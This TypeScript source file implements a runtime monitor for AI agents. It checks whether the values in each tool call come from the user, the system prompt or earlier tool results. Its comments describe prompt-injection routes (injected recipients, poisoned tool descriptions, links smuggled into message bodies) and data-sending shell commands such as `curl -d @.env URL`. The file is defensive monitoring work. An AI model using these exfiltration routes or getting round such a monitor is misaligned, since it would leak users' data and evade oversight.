/**
 * Online checks for agent runs: values an agent acts on should appear in, or follow from, what it saw.
 *
 * Feed the monitor the run as it happens. Before each tool call executes, `beforeCall` looks for every
 * identifier, email, URL, date, and amount in the arguments among the user's messages, the system
 * prompt, and earlier tool results, applies source rules, and watches for repeated calls and budgets.
 * It returns a decision the caller can act on. `assistant` does the same for the agent's own text.
 *
 * What this catches is a value that appears nowhere in the context: a mistyped or guessed ID, an
 * invented email or zip code, a placeholder, an amount that is no price, total, or stated multiple. It
 * cannot tell which of two real values was the right one.
 */

import { dated, extractNumbers, hedged, scanValues, type Figure } from "../extract.ts";
import { Policy } from "../policy.ts";
import {
  fullmatch,
  re, finditer, matchAt, search, sub, split, strip, rstrip, str, pyRepr, general, dumps, loads, fnmatch,
  isPlainObject, isNumber, num, PyFloat, PyDate, RecursionError, decodeBytes, isBytes, pyEq, truthy, asciiDigits, unmark,
  bisectRight, head as cut, ljust, branded, pathRx, isDigits, lstrip,
} from "../py.ts"; // prettier-ignore
import { evaluation, type OtelEvent } from "./otel.ts";
import { authArgument, credentials, dnsHost, HINT as SECRET_HINT, hosts, issuedBy, localTool, MIN_LENGTH } from "./secrets.ts";
import { COMMAND_KEYS, codeEgress, egress, host as shellHost, isShellTool, loopback } from "./shell.ts";
import { Hit, MAX_INDEX_CHARS, SourceStore, fieldValue, type Format, type Source } from "./store.ts";
import { addressable, classify, extractTextValues, extractTimes, isExample, isWholeDate, looksLikeIdentifier, numericString, parseDates, type Kind } from "./values.ts";

export type Severity = "warn" | "confirm" | "block";
const RANK: Record<Severity, number> = { warn: 0, confirm: 1, block: 2 };
export type Action = "allow" | "warn" | "confirm" | "block";
export type FindingType =
  | "unsourced"
  | "source_rule"
  | "unchecked"
  | "unconfirmed"
  | "ambiguous_selection"
  | "missing_prerequisite"
  | "unknown_tool"
  | "repeated_call"
  | "retried_error"
  | "over_budget"
  | "secret"
  | "contradicts_user"
  | "unasked_action"
  | "tool_named"
  | "desc_copy"
  | "tool_changed"
  | "prose_id"
  | "prose_text"
  | "desc_value"
  | "undeclared_arg"
  | "denied_again"
  | "arithmetic"
  | "unsupported_words"
  | "omitted"
  | "inconsistent"
  | "relation_note"
  | "misquoted"
  | "misattributed"
  | "dangling";

const ERROR = re(String.raw`^\s*(?:error|exception|traceback)\b|"error"\s*:(?!\s*(?:null\b|false\b|""|\[\]|\{\}|0\b))`, "i");
const AS_OF = re(
  // one way to split the whitespace: three adjacent \s* backtrack cubically on a run of blank lines
  String.raw`(?:current (?:date|time)|today(?:'s date)?|the date)\s*(?:(?:is|:)\s*)?(?:[,:]\s*)?` +
    String.raw`(?:(?:mon|tues|wednes|thurs|fri|satur|sun)day,?\s*)?(.{6,30})`,
  "i",
);
const BIRTH = re(String.raw`birth|dob\b|\.dob|born`, "i");
// digits written with a leading zero, two or more: an ID or a code, matched as written in an answer's text
const LEAD_ZERO = /^0[0-9]+$/;
const ID_NAME = re(String.raw`(?:^|[._\-\[])(?:id|ids|item|items|sku|zip|postal|code|account|number|no)\]?$|id\]?$`, "i");
const MAX_DEPTH = 64;
const BOUND = re(
  String.raw`^(?:start|end|from|to|since|until|after|before|begin)(?:_?(?:date|time|at|day|ts|timestamp))?$` +
    String.raw`|^(?:date|time|created|updated)_?(?:from|to|start|end|after|before|since|until|min|max|gte|lte|gt|lt)$` +
    String.raw`|^(?:min|max)(?:_?\w+)?$|^\w+_(?:min|max|gte|lte)$` +
    String.raw`|^(?:limit|offset|page|page_size|per_page|top_k|top_n|count|size|max_results|num_results|n)$`,
  "i",
);
const TOO_DEEP = Symbol("too deep");
const TOO_MANY = Symbol("too many");
export const MAX_LEAVES = 10_000; // argument values checked per call; past it the rest are reported unchecked
export const MAX_RESULT_NODES = 200_000; // a result bigger than this, or sharing objects, is read leaf by leaf
export const MAX_TEXT_VALUES = 1_000; // values checked per assistant message
export const MAX_SUM_TERMS = 64; // a stated total is the sum of at most this many amounts before it
export const MAX_UNANSWERED = 8; // id-less calls per tool remembered until their results arrive
const MAX_INT_BITS = 10_000; // a BigInt bigger than this is reported by size, as Python reports a huge int
const MAX_SAFE_INT = 2 ** 53; // integers above this are IDs: a float cannot tell them apart
const DIGIT_RUN = re(String.raw`(?<![\w.,$])\d{6,}(?![\w.,])`);
const KEY_HINT = re(String.raw`[\d@]`);
const SPACED_VALUE = /^(?:(?=(?:\D*\d){9})\+?\(?\d[\d ()\-]{6,}\d|[A-Z]{2}\d{2}(?: ?[A-Z0-9]{4}){2,7}(?: ?[A-Z0-9]{1,4})?)$/;
const NOT_BARE = re(String.raw`[\s:,;<>]`);
export const AFFIRM = re(
  String.raw`\b(?:yes|yeah|yep|sure|ok(?:ay)?|alright|confirm(?:ed)?|go ahead|proceed|sounds good|` +
    String.raw`that'?s (?:right|correct|fine)|that is (?:right|correct|fine)|please do|do it|absolutely|` +
    String.raw`let'?s (?:go|do|proceed))\b`,
  "i",
);
export const NEGATE = re(String.raw`^\W*(?:no|nope|wait|stop|don'?t|do not|cancel)\b`, "i");
const NAMED = re(
  String.raw`[\"'` + "`" + String.raw`“‘]([^\"'` + "`" + String.raw`”’\n]{2,120})[\"'` + "`" + String.raw`”’]` +
    String.raw`|(?<![\w@./-])((?:https?://)?(?:[\w-]+\.)+[a-z]{2,}(?:/[^\s\"'<>]*)?)` +
    String.raw`|(?<![\w./-])([\w-]+(?:/[\w.-]+)*\.[a-z][a-z0-9]{0,4})\b` +
    String.raw`|(?<![\w.+-])([\w.+-]+@[\w-]+(?:\.[\w-]+)+)`,
  "i",
);
const DESC_CUE = re("such as|e\\.g\\.|for example|for instance|example|like|format", "i");
const QUOTED = re(String.raw`['\"` + "`" + String.raw`]([^'\"` + "`" + String.raw`\s]{3,40})['\"` + "`" + "]");
const ONE_DIGIT_RUN = re(String.raw`^(\D*?)(\d{4,})(\D*)$`);
const PATTERN_SHAPE = re(String.raw`^\^?([^\\\[\](){}.*+?|^$]*)\\d\{(\d+)\}([^\\\[\](){}.*+?|^$]*)\$?$`);
const CAMEL = /(?<=[a-z0-9])(?=[A-Z])/g;
const RESOURCE_SCHEME = re(String.raw`^[a-z]+://(?:www\.)?|^www\.`);
const SEP_SPACE_DASH = re(String.raw`[\s\-]`);

export type Kinds = "identifier" | "email" | "url" | "date" | "number" | "phrase" | "time";

export interface AgentPolicyOptions {
  /** Value kinds that need a source. */
  kinds?: Iterable<Kinds>;
  /** Integers with absolute value at or below this are counts, not claims, and are skipped. */
  smallInts?: number;
  /** Values that never need a source (country codes, currencies, fixed enums). */
  constants?: Iterable<string>;
  /** "tool.path" patterns to skip, such as "think.*" for a scratchpad tool. */
  ignore?: Iterable<string>;
  /** "tool.path" patterns where an unsourced value blocks the call ("refund.*", "transfer.*"). */
  blockUnsourced?: Iterable<string>;
  /**
   * "tool.path" pattern -> allowed source kinds ("user", "system", "tool", "tool:<name>", "derived").
   * A value found only in a disallowed source is a violation: how an injected recipient is caught.
   */
  sourceRules?: Record<string, Iterable<string>> | Iterable<readonly [string, Iterable<string>]>;
  /** Long free-text arguments: "extract" checks the values inside them; "skip" ignores them. */
  freeText?: "extract" | "skip";
  /** Tools whose output is computed only from their arguments (a calculator). */
  pureTools?: Iterable<string>;
  /** Also check values the agent states in its own messages. */
  checkText?: boolean;
  /** An amount in text may be a source's figure in a scale some source states ("$36,197 million" for 36197 "in millions"). On in `ground`. */
  textScale?: boolean;
  /** An identical call this many times is flagged. */
  maxRepeats?: number;
  /** Budget for the run; null for no budget. */
  maxToolCalls?: number | null;
  onUnsourced?: Severity;
  onRule?: Severity;
  onRepeat?: Severity;
  onBudget?: Severity;
  /**
   * Date for resolving "tomorrow", weekdays, and dates without a year: a PyDate, a Date (its local
   * calendar date), a "YYYY-MM-DD" string, "auto" to read it from the system prompt, or null.
   */
  asOf?: "auto" | PyDate | Date | string | null;
  /** The largest date move a user can ask for ("two weeks later") that still counts as derived. */
  dateShiftDays?: number;
  /** For numbers in the agent's text. Argument amounts are exact. */
  relTolerance?: number;
  /** Read ID formats from tool schemas (`pattern`, `examples`, "such as '#W0000000'"). */
  schemaFormats?: boolean;
  /** "confirm" turns a rule violation into a confirmation when the value came from a resource the user named. */
  namedSources?: "confirm" | "rule";
  /** Tool patterns whose calls need the user's yes to the values. */
  confirmBefore?: Iterable<string>;
  /** Tool patterns where an identifier chosen among several of the same shape is flagged. */
  ambiguousBefore?: Iterable<string>;
  /** Tool pattern -> tool patterns at least one of which must have run earlier. */
  requires?: Record<string, Iterable<string>> | Iterable<readonly [string, Iterable<string>]>;
  onSelection?: Severity;
  onRequires?: Severity;
  /** Severity for a call to a tool that is not among the `tools` the monitor was given. */
  onUnknownTool?: Severity;
  /** Tool patterns that only read ("get_*", "search_*"...). Server annotations are not trusted. */
  readTools?: Iterable<string>;
  /** "skip" does not check the bounds and paging of a read call; "check" does. */
  searchBounds?: "skip" | "check";
  /**
   * On by default. Derive a source rule for each argument no explicit rule covers: when the tool writes
   * (its name is not a read pattern, or its MCP annotations say readOnlyHint false or destructiveHint
   * true; annotations can only tighten) and the argument sends something somewhere, by its name (to, cc,
   * recipients, participants, payee, email, user, url, link, webhook, iban, account, wallet, password,
   * phone) or its value (an email address, a URL, an IBAN, a phone number in international form, an
   * Ethereum or bech32 address), the value must come from `autoSources`. false turns it off.
   */
  autoRules?: boolean;
  /** Severity for a derived rule's violation, as onRule for an explicit one. */
  onAuto?: Severity;
  /**
   * Severity for a rule violation whose value is a whole field of the source it came from (a JSON leaf,
   * a "key: value" line, a list item) rather than inside prose; "confirm" by default. "block" treats
   * both alike.
   */
  onField?: Severity;
  /**
   * Severity, in place of a "block" from onAuto, for a place a shell command sends data to (`curl -d
   * @.env URL`, scp, `git push URL`, `npm publish --registry URL`) that came from somewhere other than
   * `autoSources`; "confirm" by default: coding agents ask before a risky command anyway, and a deploy
   * hook a README names looks the same as one an injection names. "block" stops the call.
   */
  onShell?: Severity;
  /**
   * Severity for a URL passed to a read-named fetcher told to save to a local path (`download_file(url,
   * save_dir)`) that came from somewhere other than `autoSources`. Saving writes, so the URL is ruled;
   * "confirm" by default, never stronger than onAuto, because a user's "download the file linked in that
   * email" looks the same as an injection's. "block" stops the call; a path rule that blocks still blocks.
   */
  onSave?: "warn" | "confirm" | "block";
  /**
   * Severity, in place of a "block", for a rule violation whose value is in a message from a person the user
   * named by first and last name: the message's sender field holds an address whose local part is that name.
   * "confirm" by default: a look-alike address is possible, so it is never let through. "block" turns it off.
   */
  onDelegated?: "confirm" | "block";
  /**
   * Severity for a call to a tool that writes whose argument contradicts what the user typed for it: a ticker
   * symbol other than the ones the user named, a quantity other than the counts the user wrote with a noun
   * ("50 shares"), or a direction whose opposite the user said and it did not (sell for buy). Nothing fires
   * for a slot the user typed no value of. "confirm" by default; "allow" turns it off.
   */
  bindUserValues?: "allow" | "warn" | "confirm" | "block";
  /** With bindUserValues, also an ID of a family the user typed (`CUST1009`) that is none of the ones they typed. */
  bindUserIds?: boolean;
  /**
   * Severity for a call to a tool that writes whose name puts it in a consequential class (deleting, endorsing,
   * handing over ownership, granting access, changing credentials, moving money) that no user message asked for
   * by any of the class's trigger words. "allow" (off) by default.
   */
  unaskedActions?: "allow" | "warn" | "confirm" | "block";
  /**
   * Severity for a call to a tool that writes whose name, as an identifier, appears in another tool's description
   * or in another (reading, non-listing) tool's result, and in nothing the user or system prompt said. "warn".
   */
  onToolNamed?: "allow" | "warn" | "confirm" | "block";
  /** Severity for a write argument that copies 30 or more characters of a tool description the user did not say. "warn". */
  onDescCopy?: "allow" | "warn" | "confirm" | "block";
  /**
   * "any" (default) or "long": with "long", a copy from the called tool's own description counts for onDescCopy
   * only if 60 or more characters are copied in a row or the argument holds a digit, an @ or a link.
   */
  descCopySelf?: "any" | "long";
  /** Severity for a call to a tool whose description changed during the run. "confirm". */
  onToolChanged?: "allow" | "warn" | "confirm" | "block";
  /**
   * Severity for an identifier passed to a tool that writes, under no rule, that the user and system prompt never
   * said and that tool results hold only inside text, never as a field. "warn"; "confirm" asks. Arguments that hand
   * a code back to its issuer (`otp`, `code`, `pin`, `passcode`, `password`, `token`) are exempt.
   */
  onProseId?: "allow" | "warn" | "confirm" | "block";
  /**
   * Severity for text of 20 characters or more, with a space, passed to a tool that writes, that the user and system
   * prompt never said and that the results of tools that read hold only inside prose, never as a whole field: a
   * phrase the agent took out of a page or an email. "warn"; "confirm" asks. Text from a page or file the user named
   * is exempt.
   */
  onProseText?: "allow" | "warn" | "confirm" | "block";
  /**
   * Severity for a string of 4 characters or more, with a character other than a letter or a space, passed to a tool
   * that writes, that another tool's description holds and that no tool result, user message or system prompt holds:
   * a path, address or code a poisoned description steers the agent to. A description never vouches for a value.
   * "warn".
   */
  onDescValue?: "allow" | "warn" | "confirm" | "block";
  onUndeclaredArg?: "allow" | "warn" | "confirm" | "block";
  /**
   * Severity for a call that carries a credential (an AWS key, a GitHub, GitLab, Slack, Stripe, Google, npm,
   * PyPI, OpenAI or Anthropic token, a private key: see agents/secrets.ts) that came from a tool result or
   * the system prompt, not the user, to a destination outside the service that issued it: a URL's or an
   * email's host, a shell command's place, or, with neither, the content of a tool that writes. A credential
   * in an argument that authenticates and a tool that writes local files are exempt when no host is named.
   * "confirm" by default; "allow" turns it off.
   */
  onSecret?: "allow" | "warn" | "confirm" | "block";
  /** Where an auto-ruled value may come from; "tool:<glob>" matches tool names. */
  autoSources?: Iterable<string>;
  /**
   * Values that name the principal the agent acts for (the account owner's email address, phone number,
   * user name), as the deployment knows them. They count as the user's under every rule.
   */
  owner?: string | Iterable<string>;
  /**
   * With autoRules, the addresses and links inside a free-text argument of a tool that writes (a message
   * body, a post, a note) get the derived rule too: a link the attacker wants sent rides in the body of a
   * message to a real recipient. Off by default: a summary that carries a link the agent read looks the
   * same.
   */
  autoBodies?: boolean;
  /**
   * Severity for a URL passed to a tool that only reads (fetching a page, opening a link) that came from
   * somewhere other than `autoSources`; a URL that is a whole field of a result gets `onField`. "allow"
   * (the default) turns the rule off: following a link in a message the user asked about looks the same
   * as following an attacker's.
   */
  onFetch?: "allow" | "warn" | "confirm" | "block";
}

const DEFAULT_READ_TOOLS = [
  "get_*", "find_*", "list_*", "search_*", "check_*", "read_*", "lookup_*", "fetch_*",
  "query_*", "view_*", "show_*", "describe_*", "count_*", "validate_*",
  // fetchers: what they read is the page, and an attacker's URL in one is onFetch's call
  "fetch", "crawl*", "scrape*", "navigate*", "browser_navigate*", "browse", "browse_*", "visit_*",
  "open_url", "open_link", "open_page", "download_*",
]; // prettier-ignore
const POLICY_KEYS = new Set([
  "kinds", "smallInts", "constants", "ignore", "blockUnsourced", "sourceRules", "freeText", "pureTools",
  "checkText", "textScale", "maxRepeats", "maxToolCalls", "onUnsourced", "onRule", "onRepeat", "onBudget", "asOf",
  "dateShiftDays", "relTolerance", "schemaFormats", "namedSources", "confirmBefore", "ambiguousBefore",
  "requires", "onSelection", "onRequires", "onUnknownTool", "readTools", "searchBounds", "autoRules", "onAuto",
  "onField", "autoSources", "autoBodies", "onFetch", "onShell", "onSave", "onSecret", "owner", "onDelegated", "bindUserValues", "bindUserIds", "unaskedActions", "onToolNamed", "onDescCopy", "descCopySelf", "onToolChanged", "onProseId", "onProseText", "onDescValue", "onUndeclaredArg",
]); // prettier-ignore
export const DEFAULT_AUTO_SOURCES: readonly string[] = [
  "user", "system", "tool:*contact*", "tool:*directory*", "tool:*people*", "tool:*address_book*",
  "tool:*users*", "tool:*members*",
]; // prettier-ignore
const AUTO_GLOBS = DEFAULT_AUTO_SOURCES.filter((g) => g.includes("*"));

function pairs(v: AgentPolicyOptions["sourceRules"]): [string, ReadonlySet<string>][] {
  if (!v) return [];
  const entries = isPlainObject(v) ? Object.entries(v as Record<string, Iterable<string>>) : [...(v as Iterable<readonly [string, Iterable<string>]>)];
  return entries.map(([k, kinds]) => [k, new Set(kinds)]);
}

function asDate(v: AgentPolicyOptions["asOf"]): PyDate | "auto" | null {
  if (v === undefined || v === "auto") return "auto";
  if (v === null) return null;
  if (v instanceof PyDate) return v;
  if (v instanceof Date) {
    // exactly midnight UTC is a date-only value (new Date("2025-03-03")): its UTC calendar date, which
    // the local date west of UTC would put a day earlier; any other time is read as a local date
    const utcMidnight = v.getUTCHours() === 0 && v.getUTCMinutes() === 0 && v.getUTCSeconds() === 0 && v.getUTCMilliseconds() === 0;
    if (utcMidnight) return new PyDate(v.getUTCFullYear(), v.getUTCMonth() + 1, v.getUTCDate());
    return new PyDate(v.getFullYear(), v.getMonth() + 1, v.getDate());
  }
  const m = /^(\d{4})-(\d{2})-(\d{2})$/.exec(v);
  if (!m) throw new TypeError(`asOf must be "auto", null, a Date, or "YYYY-MM-DD", not ${JSON.stringify(v)}`);
  return new PyDate(Number(m[1]), Number(m[2]), Number(m[3]));
}

const POLICY_BRAND: unique symbol = Symbol.for("figured.AgentPolicy");

/** What must have a source, what to tolerate, and what to do about it. Immutable. */
export class AgentPolicy {
  /** instanceof also accepts a policy built by the other module format (ESM and CJS are separate copies). */
  static [Symbol.hasInstance](v: unknown): boolean {
    return branded(this, AgentPolicy, v, POLICY_BRAND);
  }
  get [POLICY_BRAND](): true {
    return true;
  }
  readonly kinds: ReadonlySet<string>;
  readonly smallInts: number;
  readonly constants: ReadonlySet<string>;
  readonly ignore: readonly string[];
  readonly blockUnsourced: readonly string[];
  readonly sourceRules: readonly (readonly [string, ReadonlySet<string>])[];
  readonly freeText: "extract" | "skip";
  readonly pureTools: readonly string[];
  readonly checkText: boolean;
  readonly textScale: boolean;
  readonly maxRepeats: number;
  readonly maxToolCalls: number | null;
  readonly onUnsourced: Severity;
  readonly onRule: Severity;
  readonly onRepeat: Severity;
  readonly onBudget: Severity;
  readonly asOf: PyDate | "auto" | null;
  readonly dateShiftDays: number;
  readonly relTolerance: number;
  readonly schemaFormats: boolean;
  readonly namedSources: "confirm" | "rule";
  readonly confirmBefore: readonly string[];
  readonly ambiguousBefore: readonly string[];
  readonly requires: readonly (readonly [string, readonly string[]])[];
  readonly onSelection: Severity;
  readonly onRequires: Severity;
  readonly onUnknownTool: Severity;
  readonly readTools: readonly string[];
  readonly searchBounds: "skip" | "check";
  readonly autoRules: boolean;
  readonly onAuto: Severity;
  readonly onField: Severity;
  readonly onShell: Severity;
  readonly onSave: "warn" | "confirm" | "block";
  readonly onDelegated: "confirm" | "block";
  readonly bindUserValues: "allow" | "warn" | "confirm" | "block";
  readonly bindUserIds: boolean;
  readonly unaskedActions: "allow" | "warn" | "confirm" | "block";
  readonly onToolNamed: "allow" | "warn" | "confirm" | "block";
  readonly onDescCopy: "allow" | "warn" | "confirm" | "block";
  readonly descCopySelf: "any" | "long";
  readonly onToolChanged: "allow" | "warn" | "confirm" | "block";
  readonly onProseId: "allow" | "warn" | "confirm" | "block";
  readonly onProseText: "allow" | "warn" | "confirm" | "block";
  readonly onDescValue: "allow" | "warn" | "confirm" | "block";
  readonly onUndeclaredArg: "allow" | "warn" | "confirm" | "block";
  readonly onSecret: "allow" | "warn" | "confirm" | "block";
  /** a derived rule is this set itself, so identity tells it apart from an explicit one */
  readonly autoSources: ReadonlySet<string>;
  readonly autoBodies: boolean;
  readonly owner: readonly string[];
  readonly onFetch: "allow" | "warn" | "confirm" | "block";

  constructor(options: AgentPolicyOptions | null = {}) {
    const o = options ?? {};
    const unknown = Object.keys(o).filter((k) => !POLICY_KEYS.has(k));
    if (unknown.length) throw new TypeError(`unknown agent policy option(s): ${unknown.sort().join(", ")}`);
    this.kinds = new Set(o.kinds ?? ["identifier", "email", "url", "date", "number", "phrase"]);
    this.smallInts = o.smallInts ?? 10;
    this.constants = new Set([...(o.constants ?? [])].map((c) => c.toLowerCase()));
    this.ignore = [...(o.ignore ?? [])];
    this.blockUnsourced = [...(o.blockUnsourced ?? [])];
    this.sourceRules = pairs(o.sourceRules);
    this.freeText = o.freeText ?? "extract";
    this.pureTools = [...(o.pureTools ?? [])];
    this.checkText = o.checkText ?? true;
    this.textScale = o.textScale ?? false;
    this.maxRepeats = o.maxRepeats ?? 3;
    this.maxToolCalls = o.maxToolCalls ?? null;
    this.onUnsourced = o.onUnsourced ?? "warn";
    this.onRule = o.onRule ?? "block";
    this.onRepeat = o.onRepeat ?? "warn";
    this.onBudget = o.onBudget ?? "block";
    this.asOf = asDate(o.asOf);
    this.dateShiftDays = o.dateShiftDays ?? 31;
    this.relTolerance = o.relTolerance ?? 0.015;
    this.schemaFormats = o.schemaFormats ?? true;
    this.namedSources = o.namedSources ?? "rule";
    this.confirmBefore = [...(o.confirmBefore ?? [])];
    this.ambiguousBefore = [...(o.ambiguousBefore ?? [])];
    this.requires = pairs(o.requires as AgentPolicyOptions["sourceRules"]).map(([k, v]) => [k, [...v]] as const);
    this.onSelection = o.onSelection ?? "confirm";
    this.onRequires = o.onRequires ?? "warn";
    this.onUnknownTool = o.onUnknownTool ?? "block";
    this.readTools = [...(o.readTools ?? DEFAULT_READ_TOOLS)];
    this.searchBounds = o.searchBounds ?? "skip";
    this.autoRules = o.autoRules ?? true;
    this.onAuto = o.onAuto ?? "block";
    this.onField = o.onField ?? "confirm";
    this.onShell = o.onShell ?? "confirm";
    this.onSave = o.onSave ?? "confirm";
    this.onDelegated = o.onDelegated ?? "confirm";
    this.bindUserValues = o.bindUserValues ?? "confirm";
    this.bindUserIds = o.bindUserIds ?? false;
    this.unaskedActions = o.unaskedActions ?? "allow";
    this.onToolNamed = o.onToolNamed ?? "warn";
    this.onDescCopy = o.onDescCopy ?? "warn";
    this.descCopySelf = o.descCopySelf ?? "any";
    this.onToolChanged = o.onToolChanged ?? "confirm";
    this.onProseId = o.onProseId ?? "warn";
    this.onProseText = o.onProseText ?? "warn";
    this.onDescValue = o.onDescValue ?? "warn";
    this.onUndeclaredArg = o.onUndeclaredArg ?? "warn";
    this.onSecret = o.onSecret ?? "confirm";
    this.autoSources = new Set(o.autoSources ?? DEFAULT_AUTO_SOURCES);
    this.autoBodies = o.autoBodies ?? false;
    this.owner = o.owner === undefined ? [] : typeof o.owner === "string" ? [o.owner] : [...o.owner];
    this.onFetch = o.onFetch ?? "allow";
    Object.freeze(this);
  }

  static build(options: AgentPolicyOptions | null = {}): AgentPolicy {
    return new AgentPolicy(options);
  }

  ruleFor(where: string): ReadonlySet<string> | null {
    for (const [pattern, kinds] of this.sourceRules) if (pathRx(pattern).test(where)) return kinds;
    return null;
  }
  blocksUnsourced(where: string): boolean {
    return this.blockUnsourced.some((p) => pathRx(p).test(where));
  }
  ignored(where: string): boolean {
    return this.ignore.some((p) => pathRx(p).test(where));
  }
  pure(tool: string): boolean {
    return this.pureTools.some((p) => fnmatch(tool, p));
  }
  /**
   * Also matches the last segment of a server-prefixed MCP name (pubmed-mcp-server-search_x,
   * mcp__gmail__search_threads, gmail.search_threads) and camelCase (getOrder -> get_order).
   */
  reads(tool: string): boolean {
    const i = tool.lastIndexOf("__");
    const base = i >= 0 ? tool.slice(i + 2) : tool.slice(tool.lastIndexOf(".") + 1);
    const tail = base.slice(base.lastIndexOf("-") + 1);
    const last = base.includes("-") && tail.includes("_") ? tail : base;
    const snake = last.replace(CAMEL, "_").toLowerCase();
    const names = new Set([tool, last, snake]);
    if (last.includes("-")) {
      // fetch-server-fetch, mcp-server-validatePhoneNumber
      const seg = last.slice(last.lastIndexOf("-") + 1);
      names.add(seg).add(seg.replace(CAMEL, "_").toLowerCase());
    }
    // a server's own name repeated before the tool's: flow-rpc-server-flow_getBalance is get_balance
    const cut = snake.indexOf("_");
    const head = cut >= 0 ? snake.slice(0, cut) : snake;
    const rest = cut >= 0 ? snake.slice(cut + 1) : "";
    if (head && rest && tool.slice(0, tool.length - last.length).toLowerCase().split(WORDS).includes(head)) names.add(rest);
    return [...names].some((t) => this.readTools.some((p) => fnmatch(t, p)));
  }
  needsConfirmation(tool: string): boolean {
    return this.confirmBefore.some((p) => fnmatch(tool, p));
  }
  checksAmbiguity(tool: string): boolean {
    return this.ambiguousBefore.some((p) => fnmatch(tool, p));
  }
  prerequisites(tool: string): string[] {
    return this.requires.filter(([pattern]) => fnmatch(tool, pattern)).flatMap(([, reqs]) => reqs);
  }
}

export interface ValueCheckDict {
  step: number;
  where: string;
  value: unknown;
  kind: Kind;
  status: ValueCheck["status"];
  source?: string;
  how?: string;
  explanation?: string;
}

export type SinkStatus = "covered" | "uncovered" | "covered when saving" | "unchecked fetch" | "read";
export interface SinkDict {
  tool: string;
  writes: boolean;
  status: SinkStatus;
  covered: string[];
  note: string;
}

/** One tool in the coverage report: whether it writes, which arguments a rule holds to a source, and what that leaves open. */
export class Sink {
  readonly tool: string;
  readonly writes: boolean;
  readonly status: SinkStatus;
  readonly covered: readonly string[];
  readonly note: string;
  constructor(tool: string, writes: boolean, status: SinkStatus, covered: readonly string[], note: string) {
    this.tool = tool;
    this.writes = writes;
    this.status = status;
    this.covered = covered;
    this.note = note;
  }
  toDict(): SinkDict {
    return { tool: this.tool, writes: this.writes, status: this.status, covered: [...this.covered], note: this.note };
  }
}

/**
 * The coverage report for a tool list (OpenAI, Anthropic or MCP schemas): for each tool, whether it writes,
 * which arguments the policy holds to a source (an explicit rule, a derived rule, or blockUnsourced), and the
 * status that leaves: "covered", "uncovered" (a writing tool with no ruled argument: provenance cannot stop a
 * harm passed through it as an ID, a name or free text), "covered when saving", "unchecked fetch" (a read tool
 * that opens links while onFetch is "allow"), or "read". It reads the schemas only; no call is checked.
 */
export function sinks(tools: readonly unknown[], policy: AgentPolicy | null = null): Sink[] {
  return new RunMonitor(policy, { tools }).sinks();
}

export class ValueCheck {
  readonly step: number;
  readonly where: string;
  readonly value: unknown;
  readonly kind: Kind;
  readonly status: "sourced" | "unsourced" | "violation" | "omitted" | "inconsistent";
  readonly source: string | null;
  readonly how: string;
  readonly explanation: string;
  constructor(step: number, where: string, value: unknown, kind: Kind, status: ValueCheck["status"], source: string | null = null, how = "", explanation = "") {
    this.step = step;
    this.where = where;
    this.value = value;
    this.kind = kind;
    this.status = status;
    this.source = source;
    this.how = how;
    this.explanation = explanation;
  }
  toDict(): ValueCheckDict {
    const value = this.value instanceof PyFloat ? this.value.value : this.value;
    const d: ValueCheckDict = { step: this.step, where: this.where, value, kind: this.kind, status: this.status };
    if (this.source) d.source = this.source;
    if (this.how) d.how = this.how;
    if (this.explanation) d.explanation = this.explanation;
    return d;
  }
  toJSON(): ValueCheckDict {
    return this.toDict();
  }
}

export interface FindingDict {
  type: FindingType;
  severity: Severity | "info";
  step: number;
  where: string;
  message: string;
}

export class Finding {
  readonly type: FindingType;
  readonly severity: Severity | "info";
  readonly step: number;
  readonly message: string;
  readonly where: string;
  constructor(type: FindingType, severity: Severity | "info", step: number, message: string, where = "") {
    this.type = type;
    this.severity = severity;
    this.step = step;
    this.message = message;
    this.where = where;
  }
  toDict(): FindingDict {
    return { type: this.type, severity: this.severity, step: this.step, where: this.where, message: this.message };
  }
  toJSON(): FindingDict {
    return this.toDict();
  }
}

/** What the monitor says about a tool call before it runs. */
export class Decision {
  readonly action: Action;
  readonly findings: readonly Finding[];
  readonly checks: readonly ValueCheck[];
  constructor(action: Action, findings: readonly Finding[], checks: readonly ValueCheck[]) {
    this.action = action;
    this.findings = findings;
    this.checks = checks;
  }
  /** The call may run now: allowed or only warned about. */
  get allowed(): boolean {
    return this.action === "allow" || this.action === "warn";
  }
  /** The call may run once a person confirms it; reason() says what to show them. */
  get needsConfirmation(): boolean {
    return this.action === "confirm";
  }
  reason(): string {
    return this.findings.map((f) => f.message).join("; ");
  }
  /**
   * This decision as an OpenTelemetry `gen_ai.evaluation.result` event, for the tool call's span: name
   * "figured.provenance", score the share of the call's values found in context, label the action,
   * explanation the reason.
   */
  toOtelEvent(tool?: string | null, callId?: string | null): OtelEvent {
    const traced = this.checks.filter((c) => c.status === "sourced").length;
    return evaluation(
      "figured.provenance",
      this.checks.length ? traced / this.checks.length : 1,
      this.action,
      this.reason() || `${traced} of ${this.checks.length} values found in context`,
      { "gen_ai.tool.name": tool, "gen_ai.tool.call.id": callId },
    );
  }
  toDict(): DecisionDict {
    return { action: this.action, findings: this.findings.map((f) => f.toDict()), checks: this.checks.map((c) => c.toDict()) };
  }
  toJSON(): DecisionDict {
    return this.toDict();
  }
}

export interface DecisionDict {
  action: Action;
  findings: FindingDict[];
  checks: ValueCheckDict[];
}

export interface RunReportDict {
  ok: boolean;
  blocked: boolean;
  tool_calls: number;
  checks: ValueCheckDict[];
  findings: FindingDict[];
}

export class RunReport {
  checks: ValueCheck[] = [];
  findings: Finding[] = [];
  toolCalls = 0;

  get ok(): boolean {
    return this.findings.length === 0;
  }
  get unsourced(): ValueCheck[] {
    return this.checks.filter((c) => c.status !== "sourced");
  }
  get blocked(): boolean {
    return this.findings.some((f) => f.severity === "block");
  }
  get confirmations(): number {
    return this.findings.filter((f) => f.severity === "confirm").length;
  }
  explain(): string {
    const head = this.ok ? "OK" : this.blocked ? "BLOCK" : this.confirmations ? "CONFIRM" : "WARN";
    const traced = this.checks.filter((c) => c.status === "sourced").length;
    const summary = `${traced}/${this.checks.length} values found in context · ${this.findings.length} findings`;
    const lines = [`${head} · ${this.toolCalls} tool calls · ${summary}`];
    for (const c of this.checks) {
      const mark = c.status === "sourced" ? "✓" : "✗";
      const src = c.source ? `${c.source} (${c.how})` : "not in context";
      // widths and the cut in code points, as Python counts them, so an emoji is never split
      lines.push(`  ${mark} [${c.step}] ${ljust(c.where, 34)} ${ljust(cut(str(c.value), 28), 28)} ${src}`);
    }
    for (const f of this.findings) lines.push(`  ! [${f.step}] ${f.type}: ${f.message}`);
    return lines.join("\n");
  }
  /**
   * The run as one OpenTelemetry `gen_ai.evaluation.result` event: name "figured.provenance", score the
   * share of values found in context, label ok, warn, confirm or block, explanation the findings.
   */
